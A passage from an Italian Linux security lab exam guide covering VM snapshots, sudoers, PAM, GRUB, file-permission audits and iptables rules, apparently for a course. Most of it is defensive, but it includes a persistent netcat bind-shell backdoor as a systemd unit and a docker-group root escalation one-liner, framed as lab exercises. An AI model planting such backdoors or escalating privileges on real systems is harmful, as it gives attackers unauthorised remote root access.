uccide il lavoro:

``` bash
tmux            # o: screen ;  riattacco dopo un drop: tmux attach
```

**Trasferire file** (consegne, script, dump):

``` bash
scp -i ~/.ssh/esame solve.sh utente@IP_TARGET:~/     # desktop -> target
scp -i ~/.ssh/esame utente@IP_TARGET:~/flag.txt .    # target -> desktop
```

**Raggiungere un servizio interno** (es. web della challenge su :80
della target) dal browser del desktop:

``` bash
ssh -i ~/.ssh/esame -L 8080:localhost:80 utente@IP_TARGET   # poi apri http://localhost:8080
```

#### 0.2 Snapshot PRIMA di modificare (per tornare indietro)

Lo snapshot si fa di solito **dall’hypervisor/host** (non da dentro la
VM). Usa quello che hai:

``` bash
# VirtualBox  (dal PC del lab; NomeVM da: VBoxManage list vms)
VBoxManage snapshot "NomeVM" take "pre-esercizio"
VBoxManage snapshot "NomeVM" restore "pre-esercizio"   # VM spenta: controlvm poweroff prima
VBoxManage snapshot "NomeVM" list
VBoxManage clonevm  "NomeVM" --name PROVA --register    # copia pulita per testare lo script
VBoxManage startvm  "NomeVM" --type headless            # avvia senza finestra
VBoxManage controlvm "NomeVM" acpipowerbutton           # spegnimento pulito
VBoxManage modifyvm "NomeVM" --natpf1 'ssh,tcp,,2222,,22'  # SSH VM -> ssh -p 2222 utente@localhost

# KVM/libvirt (virsh)
virsh snapshot-create-as NomeVM pre-esercizio "stato pulito"
virsh snapshot-list NomeVM
virsh snapshot-revert NomeVM pre-esercizio

# LXD/LXC
lxc snapshot NomeContainer pre
lxc restore  NomeContainer pre

# Docker: non ha snapshot veri, ma puoi fissare lo stato in un'immagine
docker commit NomeContainer backup:pre     # ripristino: docker run ... backup:pre
```

#### 0.3 Se NON hai accesso all’hypervisor: reversibilità da dentro

Quando puoi solo stare dentro la macchina, rendi reversibili le
modifiche (soprattutto a `/etc`, dove un errore ti blocca fuori).
**etckeeper** versiona `/etc` con git:

``` bash
sudo apt install -y etckeeper          # da ora ogni modifica a /etc e' tracciata (git)
sudo etckeeper commit "stato iniziale"  # snapshot manuale
# dopo aver sbagliato:
sudo git -C /etc log --oneline
sudo git -C /etc checkout -- etc/sudoers   # ripristina un file
```

In alternativa, backup mirato prima di ogni file critico:

``` bash
sudo cp /etc/sudoers /etc/sudoers.bak            # e verifica sempre con: sudo visudo -c
sudo tar czf /root/etc-pre.tgz /etc              # backup di tutto /etc
```

> Regola: **snapshot/commit prima**, modifica, **verifica subito** (un
> comando che deve riuscire + uno che deve fallire). Se ti chiudi fuori
> da sudo/SSH, lo snapshot è l’unica via rapida.

#### 0.4 Consegna: uno script per esercizio (generato dal solver)

La consegna è **uno script bash per esercizio**. Il solver li genera già
pronti: shebang, `set -euo pipefail`, un blocco **PARAMETRI** in cima da
adattare, i comandi con `sudo`, e una **verifica finale** che stampa
`[OK]`/`[KO]`.

``` bash
./solver es
```

``` bash
./solver es 1
```

Il primo elenca gli esercizi, il secondo scrive `es01_*.sh` **e**
`es01_*_descrizione.txt` (il prof chiede **script + descrizione**: la
descrizione di solito non la leggono, ma se i comandi sono sbagliati
sì). Dalla TUI: `2` (HARDENING) → `g` → numero; subito dopo puoi
**vedere** (`v`), **editare** (`e`, apre nano/`$EDITOR`), **eseguire**
(`x`, lo lancia sul sistema e mostra `[OK]`/`[KO]`) e **salvare con
altro nome** (`n`) lo script prima di consegnarlo. Flusso di consegna:

``` bash
nano es01_sudo_un_comando.sh
```

``` bash
bash es01_sudo_un_comando.sh
```

Adatti i parametri in cima (utente, comando, IP…), lo provi **su uno
snapshot/clone pulito**, e se stampa `[OK]` lo consegni. Rimetti lo
snapshot prima dell’esercizio successivo, così ogni script parte da una
macchina intatta.

> Gli script sono verificati per **sintassi** (`bash -n`); l’esecuzione
> va provata sulla VM, perché tocca sudoers/GRUB/iptables che qui non si
> possono simulare. Per questo esiste lo snapshot.

#### 0.5 Audit del sistema (read-only, stile linpeas/Lynis — zero dipendenze)

`./solver audit` (o `d` nel menu HARDENING) fotografa la postura di
sicurezza **senza modificare nulla**: file SUID/SGID, world-writable
(symlink esclusi), regole `sudo` e `/etc/sudoers.d`, utenti con shell,
scadenza password, porte in ascolto, gruppo `docker`, `capabilities`,
cron, permessi di `/var/log`. Serve a due cose: **risolvere** i “trova
tutti i X” (SUID/SGID/world-writable) e **verificare** l’hardening
fatto. Lancialo da un utente con sudo per il quadro completo.

------------------------------------------------------------------------

### 1. sudo: un utente può eseguire solo un comando (es. nmap)

``` bash
sudo visudo -f /etc/sudoers.d/nmap
```

Contenuto:

    alice   ALL=(ALL) /usr/bin/nmap

**Verifica:** `$ sudo nmap -sn 127.0.0.1` funziona;
`$ sudo cat /etc/shadow` → “command not allowed”. `which nmap` per il
path esatto. NOPASSWD davanti al comando se non vuoi la password.

### 2. sudo: può eseguire nmap ma NON con un parametro (es. non `-p`)

sudo 1.9.10+ (c’è su trixie) interpreta un argomento che inizia con `^`
come **regex**.

    # /etc/sudoers.d/nmap
    alice   ALL=(ALL) /usr/bin/nmap, !/usr/bin/nmap ^.*-p.*$

La prima regola concede `nmap`; la seconda (negata con `!`) vieta
qualsiasi invocazione i cui argomenti contengano `-p`. **Verifica:**
`$ sudo nmap 127.0.0.1` ok; `$ sudo nmap -p 80 127.0.0.1` → negato.

Fallback senza regex (solo glob `*`):

    alice   ALL=(ALL) /usr/bin/nmap, !/usr/bin/nmap *-p*

> Limite: la blacklist copre solo le forme che scrivi. È più robusto
> l’approccio a whitelist (elenca solo le invocazioni permesse) quando
> possibile.

### 3. Trovare tutti gli eseguibili con SUID

``` bash
find / -type f -perm -4000 -print 2>/dev/null
# con dettagli:
find / -type f -perm -4000 -exec ls -l {} \; 2>/dev/null
```

`-4000` = bit SUID. (Un attaccante li cerca per privesc: cfr. GTFOBins.)

### 4. Trovare tutti gli eseguibili con SGID

``` bash
find / -type f -perm -2000 -print 2>/dev/null
```

SUID+SGID insieme: `find / -type f -perm -6000 2>/dev/null`.

### 5. Unit systemd: shell aperta sulla rete (netcat listen → /bin/bash) + connessione

> Backdoor didattica, SOLO sulla tua VM. Debian 13 usa `netcat-openbsd`
> (niente `-e`): uso una FIFO.

``` bash
sudo tee /etc/systemd/system/backdoor.service >/dev/null <<'EOF'
[Unit]
Description=netcat bind shell (lab)
After=network.target

[Service]
ExecStart=/bin/sh -c 'rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc -l -p 4444 > /tmp/f'
Restart=always

[Install]
WantedBy=multi-user.target
EOF

sudo systemctl daemon-reload
sudo systemctl enable --now backdoor.service
```

**Connessione dalla tua macchina:**

``` bash
nc <IP_DELLA_VM> 4444
```

Se hai `netcat-traditional` la riga è più semplice:
`ExecStart=/bin/nc -l -p 4444 -e /bin/bash`. Smontaggio:
`sudo systemctl disable --now backdoor.service && sudo rm /etc/systemd/system/backdoor.service`.

### 6. PAM: policy password (min 8, maiuscole, minuscole, simboli)

``` bash
sudo apt install libpam-pwquality
```

Modifica `/etc/security/pwquality.conf` (o i parametri sulla riga PAM):

    minlen = 8
    ucredit = -1    # almeno 1 maiuscola
    lcredit = -1    # almeno 1 minuscola
    ocredit = -1    # almeno 1 simbolo
    dcredit = 0     # cifre non obbligatorie (metti -1 se le vuoi)

Verifica la riga in `/etc/pam.d/common-password`:

    password requisite pam_pwquality.so retry=3

**Verifica:** `$ passwd` e prova `abc` → rifiutata; `Password1!` →
accettata. \> `*credit = -N` = minimo N caratteri di quella classe
(positivo = bonus, non obbligo).

### 7. Password a GRUB (no boot con parametri kernel non standard)

``` bash
grub-mkpasswd-pbkdf2         # digiti la password, copi l'hash grub.pbkdf2.sha512...
```

Aggiungi in `/etc/grub.d/40_custom`:

    set superusers="root"
    password_pbkdf2 root grub.pbkdf2.sha512.10000.XXXX....

Per far **avviare normalmente** le voci ma chiedere la password solo per
**editarle** (tasto `e`) o per la console, rendi le voci
`--unrestricted`: in `/etc/grub.d/10_linux` metti
`CLASS="--class gnu-linux --class gnu --class os --unrestricted"`. Poi:

``` bash
sudo update-grub
```

**Verifica:** riavvia, premi `e` su una voce → GRUB chiede
utente/password.

### 8. /var/log leggibile solo da root

``` bash
sudo chown root:root /var/log
sudo chmod 700 /var/log
```

**Verifica:** `$ ls /var/log` → “Permission denied”; `# ls /var/log` ok.
\> Caveat: alcuni servizi scrivono i log come utente dedicato (non root)
e potrebbero rompersi. \> In pratica si usa spesso `750` con gruppo
`adm` (`chmod 750 /var/log; chown root:adm /var/log`), \> ma per
l’esercizio “solo root” la risposta è `700`.

### 9. Utente che può fare `cat` dei log ma NON è admin (sudoers)

``` bash
sudo visudo -f /etc/sudoers.d/logreader
```

    logger  ALL=(root) NOPASSWD: /usr/bin/cat /var/log/*

**Verifica:** `$ sudo cat /var/log/syslog` ok; `$ sudo -l` mostra solo
quel comando; `$ sudo bash` negato. \> Caveat importante: in sudoers `*`
matcha anche `/`, quindi `sudo cat /var/log/../etc/shadow` \>
passerebbe. Per chiuderlo davvero servirebbe uno script wrapper che
`realpath` il file e rifiuta \> fuori da `/var/log`. Per l’esercizio
basta la regola sopra, ma cita il limite.

### 10. Processi con un file descriptor aperto in /var/log (lsof)

``` bash
sudo lsof +D /var/log            # ricorsivo sulla cartella
# oppure, solo i file aperti ora:
sudo lsof /var/log/*
```

Colonne utili: `COMMAND PID USER FD NAME`. (Tipicamente `rsyslogd`,
`systemd-journald`.)

### 11. Docker per privilege escalation

Se l’utente è nel gruppo `docker` (`id` per verificarlo), monta il
filesystem host e diventi root:

``` bash
docker run --rm -it -v /:/host alpine chroot /host sh
# ora sei root sull'host: es. leggi la flag / aggiungi un sudoer
cat /host/root/flag.txt    # dentro il chroot: cat /root/flag.txt
```

Perché funziona: il demone Docker gira come root, quindi chi può
parlargli (gruppo `docker`) ha di fatto root. Variante senza chroot:
`-v /etc:/mnt` e modifichi `/mnt/shadow`/`sudoers`. \> Mitigazione: non
mettere utenti non fidati nel gruppo `docker`; usa `rootless` Docker.

### 12. File nella home scrivibile da tutti (world-writable)

``` bash
find /home -type f -perm -0002 -ls 2>/dev/null
```

`-perm -0002` = bit “others write” attivo. Fix: `chmod o-w <file>`.

### 13. Cartella nella home scrivibile da tutti

``` bash
find /home -type d -perm -0002 -ls 2>/dev/null
```

Se manca lo sticky bit su una dir world-writable è peggio: aggiungi
`-not -perm -1000` per trovare quelle senza sticky
(`find /home -type d -perm -0002 -not -perm -1000 2>/dev/null`).

### 14. Utente con password che scade ogni giorno

``` bash
sudo useradd -m giorno
sudo passwd giorno
sudo chage -M 1 giorno         # max 1 giorno di validità password
```

**Verifica:** `sudo chage -l giorno` → “Maximum number of days … : 1”.
\> `chage -M` = scadenza PASSWORD. Da non confondere con `usermod -e` /
`chage -E` = scadenza \> dell’ACCOUNT. Per forzare il cambio al prossimo
login: `chage -d 0 giorno`.

------------------------------------------------------------------------

### Iptables

Preambolo comune a tutti gli scenari “accetta solo X” (default-deny
fatto bene):

``` bash
sudo iptables -F
sudo iptables -P INPUT DROP
sudo iptables -P FORWARD DROP
sudo iptables -P OUTPUT ACCEPT
sudo iptables -A INPUT -i lo -j ACCEPT                                   # loopback
sudo iptables -A INPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT
```

Rendi persistenti le regole: `sudo apt install iptables-persistent`
(salva al prompt) oppure `sudo iptables-save > /etc/iptables/rules.v4`.

### 15. Solo SSH (TCP 22)

``` bash
# (preambolo default-deny sopra) poi:
sudo iptables -A INPUT -p tcp --dport 22 -j ACCEPT
```

**Verifica:** `ssh` entra; un ping/altra porta dall’esterno cade.

### 16. SSH solo da 1.2.3.4 + webserver (80,443) da qualunque IP

``` bash
# (preambolo default-deny) poi:
sudo iptables -A INPUT -p tcp -s 1.2.3.4 --dport 22 -j ACCEPT
sudo iptables -A INPUT -p tcp -m multiport --dports 80,443 -j ACCEPT
```

SSH accettato SOLO con sorgente `1.2.3.4`; HTTP/HTTPS da ovunque.

### 17. Bloccare la navigazione Internet ma tenere il webserver funzionante

Gli utenti della macchina non devono poter navigare (niente connessioni
USCENTI nuove), ma il webserver locale deve rispondere a chi lo
contatta.

``` bash
sudo iptables -F
sudo iptables -P OUTPUT DROP                                              # blocca uscite nuove
sudo iptables -A OUTPUT -o lo -j ACCEPT
sudo iptables -A OUTPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT  # risposte del server
sudo iptables -A INPUT  -p tcp -m multiport --dports 80,443 -j ACCEPT     # richieste in ingresso
sudo iptables -A INPUT  -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT
```

Logica: il webserver riceve in INPUT (nuove) e risponde come ESTABLISHED
in OUTPUT → funziona. Un browser locale proverebbe una connessione
OUTPUT **nuova** → DROP → non naviga. \> Vuoi tenere SSH per
amministrare? aggiungi
`sudo iptables -A INPUT -p tcp --dport 22 -j ACCEPT`.

### 18. Solo SSH (22) + webserver (80,443)

``` bash
# (preambolo default-deny) poi:
sudo iptables -A INPUT -p tcp --dport 22 -j ACCEPT
sudo iptables -A INPUT -p tcp -m multiport --dports 80,443 -j ACCEPT
```

------------------------------------------------------------------------

#### Promemoria d’esame

- sudoers → sempre `visudo`, path assoluti (`which`), `sudo -l` per
  verificare.
- Permessi: `-4000` SUID, `-2000` SGID, `-0002` world-writable, `-1000`
  sticky.
- Firewall: pensa **default DROP + loopback + conntrack** e poi le
  eccezioni.
- `chage -M` password, `chage -E`/`usermod -e` account.
- Dopo ogni modifica: una verifica concreta (comando che deve riuscire +
  uno che deve fallire).

### Scenari hardening non previsti dai 18 → `./solver scenari`

Se l’esercizio non è tra i 18, genera uno **scheletro guidato** (stessa
struttura: PARAMETRI → AZIONE → `[VERIFICA]` con `[OK]`/`[KO]`) e lo
completi. Da TUI: menu → **3** (SCENARI); da shell
`./solver scenari <n>`. Lo **scheletro generico** (#9) va bene per
*qualunque* consegna nuova; gli altri sono pronti all’uso:

| \# | Scenario |
|----|----|
| 9 | Hardening **generico** (scheletro PARAMETRI/AZIONE/VERIFICA da compilare) |
| 10 | SSH: no root login, solo chiavi (password off) |
| 11 | fail2ban (ban dopo troppi tentativi SSH) |
| 12 | Kernel hardening via `sysctl` |
| 13 | Job pianificato (`cron`) |
| 14 | `/tmp` noexec,nosuid,nodev |
| 15 | `umask` di default più restrittiva |
| 16 | `auditd`: traccia accessi a un file |

> E per **vedere lo stato** del sistema (e risolvere i “trova tutti i
> X”) senza modificare nulla: `./solver audit` o il tasto **d** nel menu
> HARDENING.
